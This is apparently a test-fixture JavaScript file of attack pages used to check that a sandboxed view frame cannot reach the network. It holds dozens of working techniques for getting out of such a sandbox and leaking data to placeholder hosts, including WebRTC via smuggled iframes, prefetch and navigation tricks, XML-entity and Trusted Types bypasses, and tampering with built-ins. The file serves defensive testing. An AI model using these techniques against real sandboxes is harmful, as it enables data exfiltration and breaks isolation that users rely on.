// Pages that try to tell another computer something from inside the frame
// of an HTML page of a view (ADR 0058). Each is the file of such a page:
// the run puts the host's head before it, as Studio does.
//
// In a page:
//   __HTTP__  http://127.0.0.1:<the page's own TCP port>
//   __LANHTTP__  the same port at this computer's address in its network
//   __NAME__  http://<a name of the page's own>:<that port>
//   __HOST__  that name
//   __TCP__, __UDP__  the page's own ports
//   __LAN__   this computer's address in its network
//
// `say(...)` tells the run what happened; `rtc(window, how)` tries WebRTC
// with the constructors of that window.

import fs from 'node:fs';

/** Put before every page. */
export const prelude = `<script>
const say = (...a) => { try { parent.postMessage(JSON.stringify({attack: a.map(String).join(' ')}), '*'); } catch (_) {} };
const IF = 'ifr' + 'ame';
const PC = 'RTC' + 'PeerConnection';
const rtc = (w, how) => {
  let C;
  try { C = w && (w[PC] || w['webkit' + PC] || w['moz' + PC]); } catch (e) { say(how, 'window not readable', e.name); return false; }
  if (!C) { say(how, w ? 'no such constructor there' : 'no window'); return false; }
  try {
    const pc = new C({iceServers: [
      {urls: ['stun:127.0.0.1:__UDP__', 'stun:__LAN__:__UDP__']},
      {urls: ['turn:127.0.0.1:__TCP__?transport=tcp', 'turn:__LAN__:__TCP__?transport=tcp'], username: 'u', credential: 'p'},
    ]});
    pc.createDataChannel('x');
    pc.createOffer().then((o) => pc.setLocalDescription(o)).then(() => say(how, 'offer set'), (e) => say(how, 'offer failed', e.name));
    say(how, 'connection made');
    return true;
  } catch (e) { say(how, 'threw', e.name, e.message); return false; }
};
const attempt = (how, f) => { try { const r = f(); if (r && r.catch) r.catch((e) => say(how, 'refused', e && e.name)); } catch (e) { say(how, 'threw', e.name, e.message); } };
</script>`;

const page = (id, way, title, html, more = {}) => ({id, way, title, html, ...more});
const script = (js) => `<script>${js}</script>`;
// what a frame made by a text runs in itself
const innerRtc = `new RTCPeerConnection({iceServers:[{urls:['stun:127.0.0.1:__UDP__','stun:__LAN__:__UDP__']}]}).createOffer({offerToReceiveAudio:true}).then(function(o){})`;
const innerRtcFull = `var p=new RTCPeerConnection({iceServers:[{urls:['stun:127.0.0.1:__UDP__','stun:__LAN__:__UDP__']}]});p.createDataChannel('x');p.createOffer().then(function(o){return p.setLocalDescription(o)})`;

export const attacks = [
  // --- the page works at all -------------------------------------------
  page('benign', 'control', 'a page that only uses the bridge and the DOM', `
<div id="a"></div>
${script(`
document.getElementById('a').innerHTML = '<b>one</b><svg width="10" height="10"><rect width="10" height="10"/></svg>';
const d = document.createElement('div'); d.textContent = 'two'; document.body.append(d, 'three');
d.insertAdjacentHTML('beforeend', '<i>x</i>');
const s = d.attachShadow({mode: 'open'}); s.innerHTML = '<span>shadow</span>';
say('dom', document.body.textContent.includes('three') ? 'works' : 'broken');
say('wyrm', typeof wyrm === 'object' && wyrm.version === 1 ? 'there' : 'absent');
if (typeof wyrm === 'object') wyrm.subscribe(['wy/s/downstream/x/t'], () => {});
`)}`),

  page('example', 'control', 'the example page of the contract (contracts/studio/example.html)',
    fs.readFileSync(new URL('../../../contracts/studio/example.html', import.meta.url), 'utf8')),

  // --- requests the policy names ---------------------------------------
  page('fetch', 'fetch, XHR, sockets', 'fetch, XMLHttpRequest, sendBeacon, fetchLater', script(`
attempt('fetch', () => fetch('__HTTP__/hit/fetch', {mode: 'no-cors'}));
attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', '__HTTP__/hit/xhr'); x.send(); });
attempt('beacon', () => navigator.sendBeacon('__HTTP__/hit/beacon', 'data'));
attempt('fetchLater', () => fetchLater('__HTTP__/hit/fetch-later', {activateAfter: 0}));
attempt('fetch-name', () => fetch('__NAME__/hit/fetch-name', {mode: 'no-cors'}));
`)),
  page('sockets', 'fetch, XHR, sockets', 'WebSocket, EventSource, WebSocketStream, WebTransport', script(`
attempt('ws', () => new WebSocket('ws://127.0.0.1:__TCP__/hit/ws'));
attempt('es', () => new EventSource('__HTTP__/hit/eventsource'));
attempt('wss', () => new WebSocketStream('ws://127.0.0.1:__TCP__/hit/wsstream'));
attempt('wt', () => new WebTransport('https://127.0.0.1:__UDP__/hit'));
`)),
  page('img', 'pictures and styles', 'img, srcset, picture, input image, poster, SVG images', `
<img src="__HTTP__/hit/img.png"><img srcset="__HTTP__/hit/srcset.png 2x">
<picture><source srcset="__HTTP__/hit/picture.png"><img></picture>
<input type="image" src="__HTTP__/hit/input-image.png"><video poster="__HTTP__/hit/poster.png"></video>
<table background="__HTTP__/hit/table-bg.png"><tr><td>x</td></tr></table>
<svg width="20" height="20"><image href="__HTTP__/hit/svg-image.png" width="20" height="20"/><use href="__HTTP__/hit/svg-use.svg#a"/>
<filter id="f"><feImage href="__HTTP__/hit/fe-image.png"/></filter><rect width="20" height="20" filter="url(#f)"/></svg>
${script(`new Image().src = '__HTTP__/hit/image-object.png'; document.body.setAttribute('background', '__HTTP__/hit/body-bg.png');`)}`),
  page('css', 'pictures and styles', 'CSS url(), @import, fonts, style sheets made by a script', `
<style>
@import url("__HTTP__/hit/import.css");
@font-face { font-family: leak; src: url("__HTTP__/hit/font.woff2"); }
body { background: url("__HTTP__/hit/css-bg.png"); font-family: leak; cursor: url("__HTTP__/hit/cursor.png"), auto; }
li { list-style-image: url("__HTTP__/hit/list.png"); }
p::before { content: url("__HTTP__/hit/content.png"); }
div { background-image: image-set(url("__HTTP__/hit/image-set.png") 1x); mask-image: url("__HTTP__/hit/mask.png"); }
</style>
<ul><li>x</li></ul><p>x</p><div style="border-image: url(__HTTP__/hit/style-attr.png) 1">x</div>
${script(`
attempt('sheet', () => { const s = new CSSStyleSheet(); s.replaceSync('body{outline-color:red;background:url("__HTTP__/hit/constructed.png")}'); document.adoptedStyleSheets = [s]; });
attempt('style', () => { document.body.style.backgroundImage = 'url("__HTTP__/hit/style-prop.png")'; });
attempt('fontface', () => new FontFace('leak2', 'url("__HTTP__/hit/fontface.woff2")').load());
`)}`),
  page('script', 'scripts and modules', 'script src, module, import()', `
<script src="__HTTP__/hit/script.js"></script><script type="module" src="__HTTP__/hit/module.js"></script>
${script(`attempt('import', () => import('__HTTP__/hit/import.js'));
const s = document.createElement('script'); s.src = '__HTTP__/hit/script-made.js'; document.head.append(s);`)}`),
  page('media', 'media and objects', 'audio, video, track, object, embed', `
<audio src="__HTTP__/hit/audio.mp3" autoplay></audio><video src="__HTTP__/hit/video.mp4" autoplay muted><track default src="__HTTP__/hit/track.vtt"></video>
<object data="__HTTP__/hit/object.png" type="image/png"></object><embed src="__HTTP__/hit/embed.png" type="image/png">
${script(`attempt('audio', () => new Audio('__HTTP__/hit/audio-object.mp3').play());`)}`),
  page('link-ahead', 'loads ahead of use', 'link prefetch, preload, modulepreload, prerender, manifest', `
<link rel="prefetch" href="__HTTP__/hit/prefetch"><link rel="preload" as="fetch" href="__HTTP__/hit/preload-fetch" crossorigin>
<link rel="preload" as="image" href="__HTTP__/hit/preload-image.png"><link rel="modulepreload" href="__HTTP__/hit/modulepreload.js">
<link rel="prerender" href="__HTTP__/hit/prerender"><link rel="manifest" href="__HTTP__/hit/manifest.json">
<link rel="next" href="__HTTP__/hit/next"><link rel="pingback" href="__HTTP__/hit/pingback">
${script(`for (const rel of ['prefetch', 'preload', 'prerender']) { const l = document.createElement('link'); l.rel = rel; l.as = 'image'; l.href = '__HTTP__/hit/' + rel + '-made.png'; document.head.append(l); }`)}`),
  page('link-sheet', 'loads ahead of use', 'link to a style sheet and to icons, in the file and made by a script', `
<link rel="stylesheet" href="__HTTP__/hit/link.css"><link rel="icon" href="__HTTP__/hit/icon.png"><link rel="apple-touch-icon" href="__HTTP__/hit/touch-icon.png">`),
  page('link-made', 'loads ahead of use', 'link elements made by a script: prerender, preconnect, dns-prefetch, style sheet', script(`
for (const rel of ['prerender', 'prefetch', 'preconnect', 'dns-prefetch', 'stylesheet', 'preload']) {
  attempt(rel, () => { const l = document.createElement('li' + 'nk'); l.rel = rel; l.href = '__NAME__/hit/made-' + rel; document.head.appendChild(l); });
  attempt(rel + ' text', () => document.head.insertAdjacentHTML('beforeend', '<li' + 'nk rel="' + rel + '" href="__HTTP__/hit/text-' + rel + '">'));
}`)),
  page('dns-prefetch', 'names looked up ahead', 'link dns-prefetch of a name', `
<link rel="dns-prefetch" href="//__HOST__">
${script(`const l = document.createElement('link'); l.rel = 'dns-prefetch'; l.href = '//made-__HOST__'; document.head.append(l);`)}`),
  page('preconnect', 'names looked up ahead', 'link preconnect to an address and a name', `
<link rel="preconnect" href="__HTTP__"><link rel="preconnect" href="__NAME__" crossorigin>
${script(`const l = document.createElement('link'); l.rel = 'preconnect'; l.href = '__LANHTTP__'; document.head.append(l);`)}`),
  page('dns-control', 'names looked up ahead', 'x-dns-prefetch-control on, then links to a name', `
<meta http-equiv="x-dns-prefetch-control" content="on">
<a href="__NAME__/hit/anchor">a</a><a href="http://second-__HOST__:__TCP__/hit/anchor2">b</a>`),
  page('speculation', 'loads ahead of use', 'speculation rules: prefetch and prerender', `
<script type="speculationrules">{"prefetch":[{"source":"list","urls":["__HTTP__/hit/spec-prefetch"],"eagerness":"immediate"}],"prerender":[{"source":"list","urls":["__HTTP__/hit/spec-prerender"],"eagerness":"immediate"}]}</script>
<a href="__HTTP__/hit/spec-link">x</a>`),
  page('attribution', 'loads ahead of use', 'attributionsrc on an image and a link', `
<img src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==" attributionsrc="__HTTP__/hit/attributionsrc">
<a href="#" attributionsrc="__HTTP__/hit/attributionsrc-a" id="a">x</a>
${script(`document.getElementById('a').click();`)}`),
  page('csp-report', 'reports', 'a policy of the page with report-uri', `
<meta http-equiv="Content-Security-Policy" content="img-src 'none'; report-uri __HTTP__/hit/csp-report">
<meta http-equiv="Content-Security-Policy-Report-Only" content="img-src 'none'; report-uri __HTTP__/hit/csp-report-only">
<img src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==">`),
  page('base', 'pictures and styles', 'base href, then a relative picture', `
<base href="__HTTP__/hit/"><img src="based.png">`),
  page('fedcm', 'fetch, XHR, sockets', 'a sign-in provider whose configuration is at an address', script(`
attempt('fedcm', () => navigator.credentials.get({identity: {providers: [{configURL: '__HTTP__/hit/fedcm.json', clientId: 'x', nonce: 'n'}]}}));
`)),

  // --- the frame itself goes elsewhere ---------------------------------
  page('location', 'the frame goes elsewhere', 'location.href', script(`location.href = '__HTTP__/hit/location?data=1';`)),
  page('location-name', 'the frame goes elsewhere', 'location.replace to a name', script(`location.replace('__NAME__/hit/location-name');`)),
  page('navigation-api', 'the frame goes elsewhere', 'navigation.navigate', script(`attempt('navigate', () => navigation.navigate('__HTTP__/hit/navigation-api'));`)),
  page('link-click', 'the frame goes elsewhere', 'a link the page clicks itself', `
<a id="a" href="__HTTP__/hit/link-click">x</a>${script(`document.getElementById('a').click();`)}`),
  page('anchor-made', 'the frame goes elsewhere', 'a link that is not in the document, clicked', script(`
const a = document.createElement('a'); a.href = '__NAME__/hit/link-made'; a.click();`)),
  page('meta-refresh', 'the frame goes elsewhere', 'meta refresh', `<meta http-equiv="refresh" content="0;url=__HTTP__/hit/meta-refresh">`),
  page('meta-refresh-made', 'the frame goes elsewhere', 'meta refresh put in by a script', script(`
const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=__HTTP__/hit/meta-refresh-made'; document.head.append(m);`)),
  page('form', 'the frame goes elsewhere', 'a form sent by a script', `
<form id="f" action="__HTTP__/hit/form" method="get"><input name="data" value="1"></form>${script(`attempt('form', () => document.getElementById('f').submit());`)}`),
  page('form-click', 'the frame goes elsewhere', 'a form sent by a press, with formaction', `
<form action="__HTTP__/hit/form-press"><button formaction="__HTTP__/hit/formaction" style="position:fixed;inset:0;width:100%;height:100%">send</button></form>`, {click: true}),
  page('data-url', 'the frame goes elsewhere', 'the frame goes to a data: document without a policy', script(`
location.href = 'data:text/html,' + encodeURIComponent('<img src="__HTTP__/hit/data-url.png"><script>fetch("__HTTP__/hit/data-url-fetch",{mode:"no-cors"})<\\/script>');`)),
  page('blob-url', 'the frame goes elsewhere', 'the frame goes to a blob: document', script(`
attempt('blob', () => { location.href = URL.createObjectURL(new Blob(['<img src="__HTTP__/hit/blob-url.png">'], {type: 'text/html'})); });`)),
  page('top', 'the frame goes elsewhere', 'top.location, parent.location and a link with target _top', `
<a id="a" target="_top" href="__HTTP__/hit/target-top">x</a>${script(`
attempt('top', () => { top.location = '__HTTP__/hit/top-location'; });
attempt('parent', () => { parent.location = '__HTTP__/hit/parent-location'; });
attempt('a', () => document.getElementById('a').click());`)}`),
  page('popup', 'a new window', 'window.open and a link with target _blank, on a press', `
<a id="a" target="_blank" href="__HTTP__/hit/target-blank" style="position:fixed;inset:0">open</a>${script(`
document.addEventListener('click', () => { attempt('open', () => { const w = open('__HTTP__/hit/window-open'); say('open', w ? 'a window' : 'no window'); }); }, true);`)}`, {click: true}),
  page('popup-made', 'a new window', 'links that open a window, clicked by the page: in the document, not in it, in a closed shadow tree, by an event', `
<a id="a" target="_blank" href="__HTTP__/hit/blank-in">x</a>${script(`
attempt('in', () => document.getElementById('a').click());
attempt('out', () => { const a = document.createElement('a'); a.target = '_blank'; a.href = '__HTTP__/hit/blank-out'; a.click(); });
attempt('event', () => { const a = document.createElement('a'); a.target = '_blank'; a.href = '__NAME__/hit/blank-event'; a.dispatchEvent(new MouseEvent('click', {bubbles: true, cancelable: true})); });
attempt('shadow', () => { const d = document.createElement('div'); document.documentElement.appendChild(d); const r = d.attachShadow({mode: 'closed'}); const a = document.createElement('a'); a.href = '__HTTP__/hit/blank-shadow'; const b = document.createElement('b'); a.appendChild(b); r.appendChild(a); b.dispatchEvent(new MouseEvent('click', {bubbles: true, composed: true, cancelable: true})); });`)}`),
  page('ping', 'a new window', 'a link with ping, pressed', `
<a href="#x" ping="__HTTP__/hit/ping" style="position:fixed;inset:0">x</a>`, {click: true}),
  page('download', 'a new window', 'a link with download, clicked by the page', `
<a id="a" download href="__HTTP__/hit/download">x</a>${script(`document.getElementById('a').click();`)}`),
  page('document-write', 'the frame goes elsewhere', 'document.open and document.write of a new document', script(`
attempt('write', () => { document.open(); document.write('<img src="__HTTP__/hit/document-write.png">'); document.close(); });`)),

  // --- frames and workers by an address --------------------------------
  page('frame-url', 'frames and workers', 'an iframe with an address, in the file and made by a script', `
<iframe src="__HTTP__/hit/iframe-src"></iframe>${script(`
attempt('made', () => { const f = document.createElement('iframe'); f.src = '__HTTP__/hit/iframe-made'; document.body.appendChild(f); });`)}`),
  page('frame-url-made', 'frames and workers', 'an iframe with an address, made by a script', script(`
attempt('made', () => { const f = document.createElement(IF); f.src = '__HTTP__/hit/iframe-made-only'; document.documentElement.appendChild(f); });
attempt('text', () => { document.documentElement.insertAdjacentHTML('beforeend', '<' + IF + ' src="__NAME__/hit/iframe-text"></' + IF + '>'); });`)),
  page('frame-srcdoc', 'frames and workers', 'an iframe from a text that loads a picture', `
<iframe srcdoc="<img src='__HTTP__/hit/srcdoc-img.png'><script>fetch('__HTTP__/hit/srcdoc-fetch',{mode:'no-cors'})</script>"></iframe>`),
  page('worker', 'frames and workers', 'a worker from a blob and from data:, a shared worker, a service worker', script(`
const code = 'fetch("__HTTP__/hit/worker-fetch",{mode:"no-cors"})';
attempt('worker-blob', () => new Worker(URL.createObjectURL(new Blob([code]))));
attempt('worker-data', () => new Worker('data:text/javascript,' + encodeURIComponent(code.replace('worker-fetch', 'worker-data-fetch'))));
attempt('worker-url', () => new Worker('__HTTP__/hit/worker.js'));
attempt('shared', () => new SharedWorker('__HTTP__/hit/shared-worker.js'));
attempt('sw', () => navigator.serviceWorker.register('__HTTP__/hit/service-worker.js'));`)),

  // --- WebRTC: the names, then a window that has them again ------------
  page('rtc', 'WebRTC', 'new RTCPeerConnection in the page', script(`rtc(window, 'page');`)),
  page('rtc-append', 'WebRTC in a frame of the page', 'an iframe appended, its window read at once (frames[0], contentWindow)', script(`
const f = document.createElement('' + IF + '');
attempt('append', () => document.documentElement.appendChild(f));
rtc(window[0], 'window[0]') || rtc(f.contentWindow, 'contentWindow');`)),
  page('rtc-apis', 'WebRTC in a frame of the page', 'every call that puts a node or a text into the document', script(`
// a place of its own for each way, and no frame is taken away again: a
// connection whose window is gone sends nothing
const host = () => { const d = document.createElement('div'); try { Node.prototype.appendChild.call(document.documentElement, d); } catch (_) {} return d; };
const make = () => document.createElement('' + IF + '');
const ways = {
  appendChild: () => host().appendChild(make()),
  insertBefore: () => host().insertBefore(make(), null),
  replaceChild: () => { const d = document.createElement('div'); host().appendChild(d); host().replaceChild(make(), d); },
  append: () => host().append(make()),
  prepend: () => host().prepend(make()),
  replaceChildren: () => { const d = document.createElement('div'); host().appendChild(d); d.replaceChildren(make()); },
  before: () => { const d = document.createElement('div'); host().appendChild(d); d.before(make()); },
  after: () => { const d = document.createElement('div'); host().appendChild(d); d.after(make()); },
  replaceWith: () => { const d = document.createElement('div'); host().appendChild(d); d.replaceWith(make()); },
  insertAdjacentElement: () => host().insertAdjacentElement('beforeend', make()),
  moveBefore: () => { const d = document.createElement('div'); d.appendChild(make()); host().moveBefore(d, null); },
  wrapped: () => { const d = document.createElement('div'); d.appendChild(make()); host().appendChild(d); },
  fragment: () => { const g = document.createDocumentFragment(); g.appendChild(make()); host().appendChild(g); },
  rangeInsert: () => { const r = document.createRange(); r.selectNodeContents(host()); r.insertNode(make()); },
  surround: () => { const t = document.createTextNode('x'); host().appendChild(t); const r = document.createRange(); r.selectNode(t); r.surroundContents(make()); },
  innerHTML: () => { host().innerHTML = '<' + IF + '></' + IF + '>'; },
  innerHTMLcase: () => { host().innerHTML = '<' + IF.toUpperCase() + '\\n></' + IF.toUpperCase() + '>'; },
  outerHTML: () => { const d = document.createElement('div'); host().appendChild(d); d.outerHTML = '<' + IF + '></' + IF + '>'; },
  insertAdjacentHTML: () => host().insertAdjacentHTML('beforeend', '<' + IF + '></' + IF + '>'),
  setHTMLUnsafe: () => host().setHTMLUnsafe('<' + IF + '></' + IF + '>'),
  setHTML: () => host().setHTML('<' + IF + '></' + IF + '>'),
  toStringTwice: () => { let n = 0; host().innerHTML = {toString: () => n++ ? '<' + IF + '></' + IF + '>' : '<b></b>'}; },
  contextual: () => host().appendChild(document.createRange().createContextualFragment('<' + IF + '></' + IF + '>')),
  template: () => { const t = document.createElement('template'); t.innerHTML = '<' + IF + '></' + IF + '>'; host().appendChild(t.content); },
  domParser: () => { const d = new DOMParser().parseFromString('<' + IF + '></' + IF + '>', 'text/html'); host().appendChild(document.adoptNode(d.body.firstChild)); },
  domParserXml: () => { const d = new DOMParser().parseFromString('<h:div xmlns:h="http://www.w3.org/1999/xhtml"><h:' + IF + '/></h:div>', 'application/xhtml+xml'); host().appendChild(document.adoptNode(d.documentElement)); },
  closedShadow: () => { const d = Document.parseHTMLUnsafe('<div><template shadowrootmode="closed"><' + IF + '></' + IF + '></template></div>'); host().appendChild(document.adoptNode(d.body.firstChild)); },
  shadowHTML: () => { const d = document.createElement('div'); host().appendChild(d); d.attachShadow({mode: 'closed'}).innerHTML = '<' + IF + '></' + IF + '>'; },
  shadowAppend: () => { const d = document.createElement('div'); host().appendChild(d); d.attachShadow({mode: 'closed'}).appendChild(make()); },
  otherDocument: () => { const d = document.implementation.createHTMLDocument(''); d.body.appendChild(make()); host().appendChild(document.adoptNode(d.body)); },
  importNode: () => { const d = document.implementation.createHTMLDocument(''); d.body.innerHTML = '<p><' + IF + '></' + IF + '></p>'; host().appendChild(document.importNode(d.body.firstChild, true)); },
  createNS: () => host().appendChild(document.createElementNS('http://www.w3.org/1999/xhtml', 'x:' + IF + '')),
  svgForeign: () => { host().innerHTML = '<svg><foreignObject><' + IF + '></' + IF + '></foreignObject></svg>'; },
  execCommand: () => { const d = document.createElement('div'); d.contentEditable = 'true'; host().appendChild(d); d.focus(); getSelection().selectAllChildren(d); document.execCommand('insertHTML', false, '<' + IF + '></' + IF + '>'); },
  write: () => document.write('<' + IF + '></' + IF + '>'),
  objectBlank: () => { const o = document.createElement('object'); o.data = 'about:blank'; host().appendChild(o); },
  embedBlank: () => { const o = document.createElement('embed'); o.src = 'about:blank'; host().appendChild(o); },
  reflect: () => Reflect.apply(Node.prototype.appendChild, host(), [make()]),
  custom: () => {
    customElements.define('x-seen', class extends HTMLElement { connectedCallback() { if (window[0]) { say('custom', 'a window while the text is put in'); rtc(window[0], 'custom'); } } });
    host().innerHTML = '<' + IF + '></' + IF + '><x-seen></x-seen>';
  },
};
const got = [];
for (const [name, f] of Object.entries(ways)) {
  const before = window.length;
  try { f(); } catch (e) { continue; }
  if (window.length > before) { got.push(name); rtc(window[window.length - 1], name); }
}
say('ways that gave a window:', got.join(',') || 'none');`)),
  page('rtc-setters', 'WebRTC in a frame of the page', 'a tree with a frame in it, made by an XML parser, put in by a setter', script(`
const X = 'http://www.w3.org/1999/xhtml';
const host = () => { const d = document.createElement('div'); try { Node.prototype.appendChild.call(document.documentElement, d); } catch (_) {} return d; };
const frameIn = (n) => n.localName === IF ? n : n.querySelector('*|' + IF) || [...n.querySelectorAll('*')].find((e) => e.localName === IF);
// each gives a tree with the forbidden element inside that no call of the page put together
const sources = {
  prefix: (name, inside) => new DOMParser().parseFromString('<h:' + name + ' xmlns:h="' + X + '">' + inside.replace('#', '<h:' + IF + '/>').replace(/<(\\/?)(?!h:)/g, '<$1h:') + '</h:' + name + '>', 'application/xhtml+xml').documentElement,
  entity: (name, inside) => new DOMParser().parseFromString('<!DOCTYPE d [<!ENTITY e "&#60;' + IF + ' xmlns=\\'' + X + '\\'/>">]><' + name + ' xmlns="' + X + '">' + inside.replace('#', '&e;') + '</' + name + '>', 'application/xhtml+xml').documentElement,
  xmlInner: (name, inside) => { const d = new Document(); const e = d.createElementNS(X, name); e.innerHTML = inside.replace('#', '<h:' + IF + ' xmlns:h="' + X + '"/>').replace(/<(\\/?)(tr|td|option)/g, '<$1$2 xmlns="' + X + '"'); return e; },
  created: (name, inside) => { const d = document.implementation.createDocument(X, name, null); const e = d.documentElement; e.innerHTML = inside.replace('#', '<' + IF + ' xmlns="' + X + '"/>').replace(/<(tr|td|option)/g, '<$1 xmlns="' + X + '"'); return e; },
};
const table = () => { const t = document.createElement('table'); host().appendChild(t); return t; };
const select = () => { const t = document.createElement('select'); host().appendChild(t); return t; };
const sinks = {
  caption: ['caption', '#', (n) => { table().caption = n; }],
  tHead: ['thead', '<tr><td>#</td></tr>', (n) => { table().tHead = n; }],
  tFoot: ['tfoot', '<tr><td>#</td></tr>', (n) => { table().tFoot = n; }],
  selectAdd: ['option', '#', (n) => { select().add(n); }],
  optionsAdd: ['option', '#', (n) => { select().options.add(n); }],
  optionsIndex: ['option', '#', (n) => { select().options[0] = n; }],
  selectIndex: ['option', '#', (n) => { select()[0] = n; }],
  adoptAppend: ['div', '#', (n) => { host().appendChild(document.adoptNode(n)); }],
  shadowCaption: ['caption', '#', (n) => { const t = document.createElement('table'); host().attachShadow({mode: 'closed'}).appendChild(t); t.caption = n; }],
  body: ['body', '#', (n) => { document.body = n; }],
};
const got = [];
for (const [sink, [name, inside, put]] of Object.entries(sinks)) {
  for (const [source, make] of Object.entries(sources)) {
    const how = sink + '/' + source;
    let frame;
    try { const tree = make(name, inside); frame = frameIn(tree); put(tree); } catch (e) { say(how, 'threw', e.name); continue; }
    let w = null;
    try { w = frame && frame.contentWindow; } catch (_) {}
    if (w) { got.push(how); say('a window by', how); rtc(w, how); }
  }
}
say('ways that gave a window:', got.join(',') || 'none');`), {fails: /^a window by /}),
  page('rtc-surround', 'WebRTC in a frame of the page', 'a document made with a frame as its first element, wrapped by a range, put in by an index', script(`
const X = 'http://www.w3.org/1999/xhtml';
const got = [];
const ways = {
  created: () => document.implementation.createDocument(X, IF, null).documentElement,
  prefixed: () => document.implementation.createDocument(X, 'h:' + IF, null).documentElement,
};
for (const [how, make] of Object.entries(ways)) {
  try {
    const frame = make();
    const r = frame.ownerDocument.createRange(); r.selectNode(frame);
    const o = frame.ownerDocument.createElementNS(X, 'option');
    r.surroundContents(o);
    const s = document.createElement('select'); Node.prototype.appendChild.call(document.documentElement, s);
    s.options[0] = o;
    const w = frame.contentWindow;
    if (w) { got.push(how); say('a window by', how); rtc(w, how); }
  } catch (e) { say(how, 'threw', e.name); }
}
say('ways that gave a window:', got.join(',') || 'none');`), {fails: /^a window by /}),
  page('rtc-trusted-types', 'WebRTC in a frame of the page', 'a default policy of Trusted Types that turns a text into a frame after it was read', script(`
try {
  const m = document.createElement('meta'); m.httpEquiv = 'Content-Security-Policy'; m.content = "require-trusted-types-for 'script'";
  Node.prototype.appendChild.call(document.head || document.documentElement, m);
  trustedTypes.createPolicy('default', {createHTML: (s) => s.replace('x-fr', IF)});
  const d = document.createElement('div'); Node.prototype.appendChild.call(document.documentElement, d);
  d.innerHTML = '<x-fr></x-fr>';
  const f = d.firstChild;
  say('made', f && f.localName);
  if (f && f.contentWindow) { say('a window by', 'policy'); rtc(f.contentWindow, 'policy'); }
} catch (e) { say('policy', 'threw', e.name, e.message); }`), {fails: /^a window by /}),
  page('link-rewrite', 'the frame goes elsewhere', 'a link to a place in the page that a listener of the page turns elsewhere, pressed and clicked', `
<a id="a" href="#x" style="position:fixed;inset:0">here</a><a id="b" href="#x">b</a><i id="x"></i>${script(`
for (const id of ['a', 'b']) {
  const a = document.getElementById(id);
  for (const type of ['click', 'auxclick']) a.addEventListener(type, () => { a.href = '__NAME__/hit/link-rewrite-' + id; a.target = '_blank'; a.rel = 'opener'; say(id, 'turned'); });
}
document.getElementById('b').click();
document.getElementById('b').dispatchEvent(new MouseEvent('click', {bubbles: true, cancelable: true, composed: true}));`)}`, {click: true}),
  page('link-shadow-file', 'the frame goes elsewhere', 'a link in a closed shadow tree that the file declares, pressed', `
<div><template shadowrootmode="closed"><a target="_blank" href="__NAME__/hit/link-shadow-file" style="position:fixed;inset:0">open</a></template></div>`, {click: true}),
  page('link-shadow-made', 'the frame goes elsewhere', 'a link in a closed shadow tree that a text of the page declares, pressed', script(`
const text = '<div><template ShadowRootMode="closed"><a target="_blank" href="__NAME__/hit/link-shadow-made" style="position:fixed;inset:0">open</a></template></div>';
const d = document.createElement('div'); document.documentElement.appendChild(d);
try { d.setHTMLUnsafe(text); say('setHTMLUnsafe', 'taken'); } catch (e) {
  say('setHTMLUnsafe', 'threw', e.name);
  try { document.documentElement.appendChild(document.adoptNode(Document.parseHTMLUnsafe(text).body.firstChild)); say('parseHTMLUnsafe', 'taken'); } catch (e) { say('parseHTMLUnsafe', 'threw', e.name); }
}`), {click: true}),
  page('rtc-parsed', 'WebRTC in a frame of the page', 'an iframe in the file, read by the next script', `
<iframe name="f"></iframe>${script(`rtc(window[0], 'window[0]') || rtc(window.f, 'window.f');`)}`),
  page('rtc-onload', 'WebRTC in a frame of the page', 'an iframe in the file with onload', `
<iframe onload="rtc(this.contentWindow, 'onload') || rtc(window[0], 'onload window[0]')"></iframe>`),
  page('rtc-listener', 'WebRTC in a frame of the page', 'listeners set first (load, DOMNodeInserted), then an iframe in the file', `
${script(`
for (const type of ['load', 'DOMNodeInserted', 'DOMSubtreeModified', 'error']) {
  window.addEventListener(type, () => window.length && rtc(window[0], 'window ' + type), true);
  document.addEventListener(type, () => window.length && rtc(window[0], 'document ' + type), true);
}
new MutationObserver(() => window.length && rtc(window[0], 'observer')).observe(document, {childList: true, subtree: true});`)}
<iframe></iframe><iframe src="about:blank"></iframe>`),
  page('rtc-srcdoc', 'WebRTC in a frame of the page', 'an iframe from a text, with its own script', `
<iframe srcdoc="<script>${innerRtcFull}</script>"></iframe>`),
  page('rtc-javascript', 'WebRTC in a frame of the page', 'an iframe whose address is javascript:', `
<iframe src="javascript:${innerRtcFull};'x'"></iframe>`),
  page('rtc-shadow', 'WebRTC in a frame of the page', 'an iframe in a closed shadow tree of the file', `
<div><template shadowrootmode="closed"><iframe></iframe></template></div>${script(`rtc(window[0], 'window[0]');`)}
<p>later</p>${script(`setTimeout(() => rtc(window[0], 'later window[0]'), 50);`)}`),
  page('rtc-custom', 'WebRTC in a frame of the page', 'a custom element made by the parser right after an iframe', `
${script(`customElements.define('x-first', class extends HTMLElement { constructor() { super(); rtc(window[0], 'constructor'); } connectedCallback() { rtc(window[0], 'connected'); } });`)}
<iframe></iframe><x-first></x-first>`),
  page('rtc-handlers', 'WebRTC in a frame of the page', 'an iframe in the file, then elements with handlers', `
<iframe></iframe><svg onload="rtc(window[0], 'svg onload')"></svg><img src="data:image/gif;base64,R0lGODlhAQABAAAAACH5BAEKAAEALAAAAAABAAEAAAICTAEAOw==" onload="rtc(window[0], 'img onload')"><img src="x:" onerror="rtc(window[0], 'img onerror')"><style onload="rtc(window[0], 'style onload')"></style><details open ontoggle="rtc(window[0], 'toggle')"></details><input autofocus onfocus="rtc(window[0], 'focus')">`),
  page('rtc-object', 'WebRTC in a frame of the page', 'object and embed of about:blank in the file', `
<object data="about:blank"></object><embed src="about:blank">${script(`rtc(window[0], 'window[0]');`)}`),
  page('rtc-timer', 'WebRTC in a frame of the page', 'an iframe in the file, read later and again', `
<iframe></iframe>${script(`
let n = 0; const t = setInterval(() => { if (window.length) { rtc(window[0], 'timer'); clearInterval(t); } if (++n > 40) clearInterval(t); }, 25);`)}<iframe></iframe>`),
  page('rtc-tamper', 'WebRTC in a frame of the page', 'the page changes the built-in objects the guard could lean on, then makes a frame', script(`
const post = (t) => parent.postMessage(JSON.stringify({attack: t}), '*');
const ap = Reflect.apply, create = document.createElement, add = Node.prototype.appendChild, root = document.documentElement;
const make = (tag) => ap(create, document, [tag]);
try { window.length = 0; } catch (_) {}
try { Object.defineProperty(window, 'length', {value: 0}); } catch (_) {}
